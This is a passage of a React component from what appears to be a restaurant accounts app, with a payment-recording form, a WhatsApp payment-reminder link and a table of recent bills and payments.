          <input aria-label="Payment reference" className="w-40 px-2 py-1 border border-jaman-border rounded-lg" placeholder="Reference" value={reference} onChange={(e) => setReference(e.target.value)} />
          <button type="button" onClick={pay} className="px-3 py-1.5 rounded-lg bg-jaman-navy text-white font-bold">Record payment</button>
          <a className="font-bold text-emerald-700 underline" target="_blank" rel="noreferrer" href={`https://wa.me/${phone.replace(/[^0-9]/g, '').length === 10 ? '91' : ''}${phone.replace(/[^0-9]/g, '')}?text=${encodeURIComponent(`Hello ${account?.name || ''}, a gentle reminder that ${formatINR(balance.outstanding)} is due on your account with ${db.restaurant.name}. Thank you!`)}`}>Send reminder</a>
        </div>
      )}
      {error && <p role="alert" className="text-rose-700 font-bold">{error}</p>}
      {statement.length > 0 && (
        <table className="w-full text-left">
          <thead className="text-slate-500 uppercase"><tr><th>Date</th><th>Entry</th><th className="text-right">Amount</th><th className="text-right">Balance</th></tr></thead>
          <tbody>
            {statement.slice(-10).reverse().map((e, i) => <tr key={i} className="border-t border-slate-100"><td className="py-1">{formatDate(e.at)}</td><td>{e.kind === 'BILL' ? 'Bill' : 'Payment'} · {e.reference}</td><td className="text-right">{formatINR(e.amount)}</td><td className="text-right font-bold">{formatINR(e.balance)}</td></tr>)}
          </tbody>
        </table>
      )}
    </div>
  );
};
